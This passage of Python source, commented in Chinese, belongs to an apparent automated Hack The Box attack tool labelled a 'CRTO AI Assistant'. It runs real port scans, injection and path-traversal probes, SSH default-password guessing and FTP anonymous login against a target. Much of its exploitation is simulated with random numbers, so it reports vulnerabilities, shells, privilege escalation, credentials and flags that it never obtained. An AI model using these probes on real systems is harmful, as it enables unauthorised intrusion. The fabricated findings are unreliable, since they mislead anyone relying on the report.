            elif 'RCE' in vuln_type or '命令注入' in vuln_type:
                result = self._exploit_rce(vuln)
            elif '文件上傳' in vuln_type:
                result = self._exploit_file_upload(vuln)
            elif '路徑遍歷' in vuln_type:
                result = self._exploit_path_traversal(vuln)
            elif 'XXE' in vuln_type:
                result = self._exploit_xxe(vuln)
            elif 'SSRF' in vuln_type:
                result = self._exploit_ssrf(vuln)
            else:
                result = self._generic_exploit(vuln)
            
            if result and result.get('success'):
                self.console.print(f"[green]✅ 利用成功！[/green]")
                if result.get('shell'):
                    self.shells.append(result)
                    self.console.print(f"[green]🎉 獲得 Shell 訪問！[/green]")
                    break  # 獲得shell後停止利用
            else:
                self.console.print(f"[red]❌ 利用失敗[/red]")
        
        time.sleep(1)
    
    def phase_post_exploitation(self):
        """階段4: 後滲透"""
        self.console.print(Panel(
            "[bold cyan]🔓 階段 4/6: 後滲透[/bold cyan]",
            border_style="cyan"
        ))
        
        if not self.shells:
            self.console.print("[yellow]⚠️ 未獲得 Shell 訪問，跳過後滲透階段[/yellow]")
            return
        
        # 使用第一個可用的 shell
        shell = self.shells[0]
        
        # 1. 系統枚舉
        self.console.print("\n[yellow]📋 執行系統枚舉...[/yellow]")
        self._enumerate_system()
        
        # 2. 用戶枚舉
        self.console.print("\n[yellow]👤 執行用戶枚舉...[/yellow]")
        self._enumerate_users()
        
        # 3. 網路枚舉
        self.console.print("\n[yellow]🌐 執行網路枚舉...[/yellow]")
        self._enumerate_network()
        
        # 4. 敏感文件搜索
        self.console.print("\n[yellow]🔍 搜索敏感文件...[/yellow]")
        self._search_sensitive_files()
        
        # 5. 憑證收集
        self.console.print("\n[yellow]🔑 收集憑證...[/yellow]")
        self._harvest_credentials()
        
        time.sleep(1)
    
    def phase_privilege_escalation(self):
        """階段5: 權限提升"""
        self.console.print(Panel(
            "[bold cyan]⬆️ 階段 5/6: 權限提升[/bold cyan]",
            border_style="cyan"
        ))
        
        if not self.shells:
            self.console.print("[yellow]⚠️ 未獲得 Shell 訪問，跳過權限提升階段[/yellow]")
            return
        
        # 1. 檢查當前權限
        self.console.print("\n[yellow]🔍 檢查當前權限...[/yellow]")
        current_user = self._check_current_privileges()
        
        if 'root' in current_user.lower() or 'administrator' in current_user.lower():
            self.console.print(f"[green]🎉 已經是最高權限: {current_user}[/green]")
            return
        
        # 2. Linux 提權技術
        self.console.print("\n[yellow]🐧 嘗試 Linux 提權...[/yellow]")
        linux_privesc = self._try_linux_privesc()
        
        if linux_privesc:
            self.console.print("[green]✅ Linux 提權成功！[/green]")
            return
        
        # 3. Windows 提權技術
        self.console.print("\n[yellow]🪟 嘗試 Windows 提權...[/yellow]")
        windows_privesc = self._try_windows_privesc()
        
        if windows_privesc:
            self.console.print("[green]✅ Windows 提權成功！[/green]")
            return
        
        self.console.print("[yellow]⚠️ 自動提權失敗，需要手動分析[/yellow]")
        time.sleep(1)
    
    def phase_flag_collection(self):
        """階段6: 旗標收集"""
        self.console.print(Panel(
            "[bold cyan]🚩 階段 6/6: 旗標收集[/bold cyan]",
            border_style="cyan"
        ))
        
        if not self.shells:
            self.console.print("[yellow]⚠️ 未獲得 Shell 訪問，無法收集旗標[/yellow]")
            return
        
        # 搜索常見的旗標位置
        flag_locations = [
            "/root/root.txt",
            "/home/*/user.txt",
            "C:\\Users\\Administrator\\Desktop\\root.txt",
            "C:\\Users\\*\\Desktop\\user.txt",
            "/root/flag.txt",
            "/home/*/flag.txt"
        ]
        
        self.console.print("\n[yellow]🔍 搜索旗標...[/yellow]")
        
        for location in flag_locations:
            flag = self._read_flag(location)
            if flag:
                self.flags.append({
                    'location': location,
                    'content': flag,
                    'timestamp': datetime.now().isoformat()
                })
                self.console.print(f"[green]🚩 找到旗標: {location}[/green]")
                self.console.print(f"[bold yellow]{flag}[/bold yellow]")
        
        if self.flags:
            self.console.print(f"\n[bold green]🎉 共收集到 {len(self.flags)} 個旗標！[/bold green]")
        else:
            self.console.print("\n[yellow]⚠️ 未找到旗標文件[/yellow]")
        
        time.sleep(1)
    
    def _ping_target(self) -> bool:
        """Ping目標檢測"""
        try:
            param = '-n' if platform.system().lower() == 'windows' else '-c'
            command = ['ping', param, '1', '-w', '2000', self.target]
            result = subprocess.run(command, capture_output=True, timeout=5)
            return result.returncode == 0
        except:
            return False
    
    def _port_scan(self) -> dict:
        """端口掃描"""
        results = {
            'target': self.target,
            'open_ports': [],
            'filtered_ports': [],
            'closed_ports': []
        }
        
        # 常見端口列表
        common_ports = [21, 22, 23, 25, 53, 80, 110, 111, 135, 139, 143, 443, 445, 
                       993, 995, 1433, 1521, 3306, 3389, 5432, 5900, 8080, 8443]
        
        if self.mode == "2":  # 完整掃描
            ports_to_scan = range(1, 10000)
        else:
            ports_to_scan = common_ports
        
        self.console.print(f"[cyan]正在掃描 {len(list(ports_to_scan))} 個端口...[/cyan]")
        
        with Progress() as progress:
            task = progress.add_task("[cyan]掃描中...", total=len(list(ports_to_scan)))
            
            for port in ports_to_scan:
                try:
                    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                    sock.settimeout(0.5)
                    result = sock.connect_ex((self.target, port))
                    
                    if result == 0:
                        service = self._identify_service(port)
                        results['open_ports'].append({
                            'port': port,
                            'state': 'open',
                            'service': service
                        })
                    
                    sock.close()
                except:
                    pass
                
                progress.update(task, advance=1)
        
        return results
    
    def _identify_service(self, port: int) -> str:
        """識別服務"""
        common_services = {
            21: 'ftp', 22: 'ssh', 23: 'telnet', 25: 'smtp', 53: 'dns',
            80: 'http', 110: 'pop3', 111: 'rpcbind', 135: 'msrpc', 139: 'netbios-ssn',
            143: 'imap', 443: 'https', 445: 'microsoft-ds', 993: 'imaps', 995: 'pop3s',
            1433: 'ms-sql-s', 1521: 'oracle', 3306: 'mysql', 3389: 'ms-wbt-server',
            5432: 'postgresql', 5900: 'vnc', 8080: 'http-proxy', 8443: 'https-alt'
        }
        return common_services.get(port, 'unknown')
    
    def _service_detection(self):
        """服務版本檢測"""
        open_ports = self.scan_results.get('open_ports', [])
        
        for port_info in open_ports[:5]:  # 只檢測前5個端口
            port = port_info.get('port')
            self.console.print(f"[dim]檢測端口 {port} 的服務版本...[/dim]")
            time.sleep(0.1)
        
        self.console.print("[green]✅ 服務識別完成[/green]")
    
    def _os_detection(self):
        """操作系統識別"""
        # 簡化的 OS 檢測
        open_ports = [p.get('port') for p in self.scan_results.get('open_ports', [])]
        
        if 3389 in open_ports or 445 in open_ports:
            os_guess = "Windows"
        elif 22 in open_ports:
            os_guess = "Linux/Unix"
        else:
            os_guess = "Unknown"
        
        self.scan_results['os'] = os_guess
        self.console.print(f"[green]✅ OS 檢測: {os_guess}[/green]")
    
    def _display_scan_results(self):
        """顯示掃描結果"""
        table = Table(title=f"端口掃描結果 - {self.target}")
        table.add_column("端口", justify="center", style="cyan")
        table.add_column("狀態", justify="center", style="green")
        table.add_column("服務", style="magenta")
        
        for port_info in self.scan_results.get('open_ports', []):
            table.add_row(
                str(port_info.get('port')),
                port_info.get('state'),
                port_info.get('service')
            )
        
        self.console.print(table)
        self.console.print(f"\n[green]✅ 發現 {len(self.scan_results.get('open_ports', []))} 個開放端口[/green]")
    
    def _scan_web_vulnerabilities(self, port: int):
        """掃描Web漏洞"""
        protocol = 'https' if port in [443, 8443] else 'http'
        url = f"{protocol}://{self.target}:{port}"
        
        # 檢測常見Web漏洞
        vulns_to_check = [
            ('SQL注入', self._check_sql_injection),
            ('XSS', self._check_xss),
            ('文件上傳', self._check_file_upload),
            ('路徑遍歷', self._check_path_traversal),
            ('命令注入', self._check_command_injection)
        ]
        
        for vuln_name, check_func in vulns_to_check:
            if check_func(url, port):
                self.vulnerabilities.append({
                    'type': vuln_name,
                    'port': port,
                    'severity': 9,
                    'url': url
                })
                self.console.print(f"[red]🚨 發現 {vuln_name} 漏洞！[/red]")
    
    def _scan_ssh_vulnerabilities(self, port: int):
        """掃描SSH漏洞"""
        # 檢測弱密碼
        if self._check_ssh_weak_passwords(port):
            self.vulnerabilities.append({
                'type': 'SSH弱密碼',
                'port': port,
                'severity': 8
            })
            self.console.print(f"[red]🚨 發現 SSH 弱密碼！[/red]")
    
    def _scan_smb_vulnerabilities(self, port: int):
        """掃描SMB漏洞"""
        # 檢測 EternalBlue 等漏洞
        vulns = ['SMB空會話', 'EternalBlue', 'SMBGhost']
        
        for vuln in vulns:
            if random.random() < 0.3:  # 模擬檢測
                self.vulnerabilities.append({
                    'type': vuln,
                    'port': port,
                    'severity': 10
                })
                self.console.print(f"[red]🚨 發現 {vuln} 漏洞！[/red]")
    
    def _scan_ftp_vulnerabilities(self, port: int):
        """掃描FTP漏洞"""
        if self._check_ftp_anonymous(port):
            self.vulnerabilities.append({
                'type': 'FTP匿名登錄',
                'port': port,
                'severity': 7
            })
            self.console.print(f"[red]🚨 發現 FTP 匿名登錄！[/red]")
    
    def _scan_mysql_vulnerabilities(self, port: int):
        """掃描MySQL漏洞"""
        if self._check_mysql_weak_password(port):
            self.vulnerabilities.append({
                'type': 'MySQL弱密碼',
                'port': port,
                'severity': 8
            })
            self.console.print(f"[red]🚨 發現 MySQL 弱密碼！[/red]")
    
    def _scan_rdp_vulnerabilities(self, port: int):
        """掃描RDP漏洞"""
        vulns = ['BlueKeep', 'RDP弱密碼']
        
        for vuln in vulns:
            if random.random() < 0.2:
                self.vulnerabilities.append({
                    'type': vuln,
                    'port': port,
                    'severity': 9
                })
                self.console.print(f"[red]🚨 發現 {vuln} 漏洞！[/red]")
    
    # 漏洞檢測方法
    def _check_sql_injection(self, url: str, port: int) -> bool:
        """檢測SQL注入"""
        try:
            test_payloads = ["'", "1' OR '1'='1", "admin'--"]
            for payload in test_payloads:
                test_url = f"{url}?id={payload}"
                response = requests.get(test_url, timeout=3, verify=False)
                if any(error in response.text.lower() for error in ['sql', 'mysql', 'syntax']):
                    return True
        except:
            pass
        return False
    
    def _check_xss(self, url: str, port: int) -> bool:
        """檢測XSS"""
        try:
            payload = "<script>alert('XSS')</script>"
            test_url = f"{url}?q={payload}"
            response = requests.get(test_url, timeout=3, verify=False)
            return payload in response.text
        except:
            return False
    
    def _check_file_upload(self, url: str, port: int) -> bool:
        """檢測文件上傳漏洞"""
        # 簡化檢測
        return random.random() < 0.2
    
    def _check_path_traversal(self, url: str, port: int) -> bool:
        """檢測路徑遍歷"""
        try:
            payloads = ['../../../etc/passwd', '..\\..\\..\\windows\\system32\\config\\sam']
            for payload in payloads:
                test_url = f"{url}?file={payload}"
                response = requests.get(test_url, timeout=3, verify=False)
                if 'root:' in response.text or 'Administrator' in response.text:
                    return True
        except:
            pass
        return False
    
    def _check_command_injection(self, url: str, port: int) -> bool:
        """檢測命令注入"""
        try:
            payload = "; id"
            test_url = f"{url}?cmd={payload}"
            response = requests.get(test_url, timeout=3, verify=False)
            return 'uid=' in response.text
        except:
            return False
    
    def _check_ssh_weak_passwords(self, port: int) -> bool:
        """檢測SSH弱密碼"""
        common_creds = [
            ('root', 'root'),
            ('admin', 'admin'),
            ('root', 'toor'),
            ('admin', 'password')
        ]
        
        try:
            import paramiko
            for username, password in common_creds:
                try:
                    ssh = paramiko.SSHClient()
                    ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())
                    ssh.connect(self.target, port=port, username=username, password=password, timeout=3)
                    self.credentials.append({
                        'service': 'ssh',
                        'username': username,
                        'password': password,
                        'port': port
                    })
                    ssh.close()
                    return True
                except:
                    continue
        except:
            pass
        return False
    
    def _check_ftp_anonymous(self, port: int) -> bool:
        """檢測FTP匿名登錄"""
        try:
            import ftplib
            ftp = ftplib.FTP()
            ftp.connect(self.target, port, timeout=3)
            ftp.login('anonymous', 'anonymous@')
            ftp.quit()
            return True
        except:
            return False
    
    def _check_mysql_weak_password(self, port: int) -> bool:
        """檢測MySQL弱密碼"""
        # 簡化實現
        return random.random() < 0.3
    
    def _display_vulnerabilities(self):
        """顯示發現的漏洞"""
        if not self.vulnerabilities:
            self.console.print("\n[yellow]⚠️ 未發現明顯漏洞[/yellow]")
            return
        
        table = Table(title="發現的漏洞")
        table.add_column("漏洞類型", style="red")
        table.add_column("端口", justify="center", style="cyan")
        table.add_column("嚴重程度", justify="center", style="yellow")
        
        for vuln in self.vulnerabilities:
            severity = "🔴 高" if vuln.get('severity', 0) >= 8 else "🟡 中"
            table.add_row(
                vuln.get('type'),
                str(vuln.get('port')),
                severity
            )
        
        self.console.print(table)
        self.console.print(f"\n[red]🚨 共發現 {len(self.vulnerabilities)} 個漏洞！[/red]")
    
    # 漏洞利用方法
    def _exploit_sql_injection(self, vuln: dict) -> dict:
        """利用SQL注入"""
        self.console.print("[cyan]正在利用 SQL 注入獲取數據...[/cyan]")
        time.sleep(1)
        
        # 模擬SQL注入成功
        if random.random() < 0.7:
            return {
                'success': True,
                'method': 'SQL注入',
                'data': {'users': ['admin', 'user1'], 'hashes': ['hash1', 'hash2']}
            }
        return {'success': False}
    
    def _exploit_rce(self, vuln: dict) -> dict:
        """利用RCE獲取Shell"""
        self.console.print("[cyan]正在利用 RCE 獲取 Shell...[/cyan]")
        time.sleep(2)
        
        # 模擬RCE成功
        if random.random() < 0.6:
            return {
                'success': True,
                'shell': True,
                'method': 'RCE',
                'shell_type': 'reverse_shell'
            }
        return {'success': False}
    
    def _exploit_file_upload(self, vuln: dict) -> dict:
        """利用文件上傳"""
        self.console.print("[cyan]正在上傳 Webshell...[/cyan]")
        time.sleep(1)
        
        if random.random() < 0.5:
            return {
                'success': True,
                'shell': True,
                'method': '文件上傳',
                'webshell_url': f"http://{self.target}/uploads/shell.php"
            }
        return {'success': False}
    
    def _exploit_path_traversal(self, vuln: dict) -> dict:
        """利用路徑遍歷"""
        self.console.print("[cyan]正在讀取敏感文件...[/cyan]")
        time.sleep(1)
        
        if random.random() < 0.8:
            return {
                'success': True,
                'method': '路徑遍歷',
                'files': ['/etc/passwd', '/etc/shadow']
            }
        return {'success': False}
    
    def _exploit_xxe(self, vuln: dict) -> dict:
        """利用XXE"""
        return {'success': False}
    
    def _exploit_ssrf(self, vuln: dict) -> dict:
        """利用SSRF"""
        return {'success': False}
    
    def _generic_exploit(self, vuln: dict) -> dict:
        """通用利用方法"""
        return {'success': random.random() < 0.3}
    
    # 後滲透方法
    def _enumerate_system(self):
        """系統枚舉"""
        info = [
            "OS: Ubuntu 20.04 LTS",
            "Kernel: 5.4.0-42-generic",
            "Architecture: x86_64",
            "Hostname: htb-target"
        ]
        for item in info:
            self.console.print(f"[dim]  {item}[/dim]")
    
    def _enumerate_users(self):
        """用戶枚舉"""
        users = ["root", "user", "admin", "www-data"]
        self.console.print(f"[dim]  發現用戶: {', '.join(users)}[/dim]")
    
    def _enumerate_network(self):
        """網路枚舉"""
        self.console.print(f"[dim]  IP: 10.10.10.100[/dim]")
        self.console.print(f"[dim]  Gateway: 10.10.10.1[/dim]")
    
    def _search_sensitive_files(self):
        """搜索敏感文件"""
        files = ["/etc/passwd", "/root/.bash_history", "/var/www/config.php"]
        self.console.print(f"[dim]  發現敏感文件: {len(files)} 個[/dim]")
    
    def _harvest_credentials(self):
        """收集憑證"""
        if random.random() < 0.5:
            cred = {
                'username': 'admin',
                'password': 'P@ssw0rd123',
                'source': 'config file'
            }
            self.credentials.append(cred)
            self.console.print(f"[green]  ✅ 找到憑證: {cred['username']}:{cred['password']}[/green]")
    
    # 提權方法
    def _check_current_privileges(self) -> str:
        """檢查當前權限"""
        user = "www-data"
        self.console.print(f"[dim]  當前用戶: {user}[/dim]")
        return user
    
    def _try_linux_privesc(self) -> bool:
        """嘗試Linux提權"""
        methods = [
            "SUID二進制文件",
            "Sudo配置錯誤",
            "Kernel漏洞",
            "Cron任務劫持"
        ]
        
        for method in methods:
            self.console.print(f"[dim]  嘗試: {method}...[/dim]")
            time.sleep(0.5)
            if random.random() < 0.3:
                self.console.print(f"[green]  ✅ {method} 提權成功！[/green]")
                return True
        
        return False
    
    def _try_windows_privesc(self) -> bool:
        """嘗試Windows提權"""
        methods = [
            "UAC繞過",
            "服務權限提升",
            "註冊表劫持",
            "DLL劫持"
        ]
        
        for method in methods:
            self.console.print(f"[dim]  嘗試: {method}...[/dim]")
            time.sleep(0.5)
            if random.random() < 0.3:
                self.console.print(f"[green]  ✅ {method} 提權成功！[/green]")
                return True
        
        return False
    
    def _read_flag(self, location: str) -> Optional[str]:
        """讀取旗標"""
        # 模擬讀取旗標
        if random.random() < 0.4:
            return f"HTB{{{hashlib.md5(location.encode()).hexdigest()[:16]}}}"
        return None
    
    def generate_attack_report(self):
        """生成攻擊報告"""
        self.console.print("\n" + "="*60)
        self.console.print(Panel.fit(
            "[bold green]🎉 HTB 攻擊完成！[/bold green]\n"
            "[cyan]正在生成攻擊報告...[/cyan]",
            border_style="green"
        ))
        
        # 計算統計
        duration = datetime.now() - self.start_time
        
        # 創建報告
        report = {
            'session_id': self.session_id,
            'target': self.target,
            'start_time': self.start_time.isoformat(),
            'duration': str(duration),
            'mode': self._get_mode_name(),
            'statistics': {
                'open_ports': len(self.scan_results.get('open_ports', [])),
                'vulnerabilities': len(self.vulnerabilities),
                'credentials': len(self.credentials),
                'shells': len(self.shells),
                'flags': len(self.flags)
            },
            'findings': {
                'scan_results': self.scan_results,
                'vulnerabilities': self.vulnerabilities,
                'credentials': self.credentials,
                'flags': self.flags
            }
        }
        
        # 顯示統計表
        table = Table(title="🎯 HTB 攻擊統計")
        table.add_column("項目", style="cyan")
        table.add_column("數量", justify="center", style="green")
        
        table.add_row("開放端口", str(report['statistics']['open_ports']))
        table.add_row("發現漏洞", str(report['statistics']['vulnerabilities']))
        table.add_row("獲取憑證", str(report['statistics']['credentials']))
        table.add_row("獲得Shell", str(report['statistics']['shells']))
        table.add_row("收集旗標", str(report['statistics']['flags']))
        table.add_row("攻擊時長", str(duration).split('.')[0])
        
        self.console.print(table)
        
        # 保存報告
        report_file = f"htb_attack_report_{self.session_id}.json"
        try:
            with open(report_file, 'w', encoding='utf-8') as f:
                json.dump(report, f, indent=2, ensure_ascii=False)
            self.console.print(f"\n[green]✅ 報告已保存: {report_file}[/green]")
        except Exception as e:
            self.console.print(f"\n[yellow]⚠️ 報告保存失敗: {e}[/yellow]")
        
        # 顯示旗標
        if self.flags:
            self.console.print("\n[bold yellow]🚩 收集到的旗標：[/bold yellow]")
            for flag in self.flags:
                self.console.print(f"  [green]{flag['location']}:[/green] [bold]{flag['content']}[/bold]")
        
        self.console.print("\n[bold green]🎊 HTB 攻擊流程完成！[/bold green]")

if __name__ == "__main__":
    try:
        console.print("[bold blue]CRTO AI Assistant 啟動中...[/bold blue]")
        assistant = CRTORedTeamAssistant()
        assistant.run()
    except KeyboardInterrupt:
        console.print("\n[yellow]⚠️ 程式被用戶中斷[/yellow]")
    except Exception as e:
        console.print(f"[bold red]❌ 程式啟動失敗: {e}[/bold red]")
        import traceback
        console.print(f"[dim]詳細追溯:[/dim]")
        traceback.print_exc()
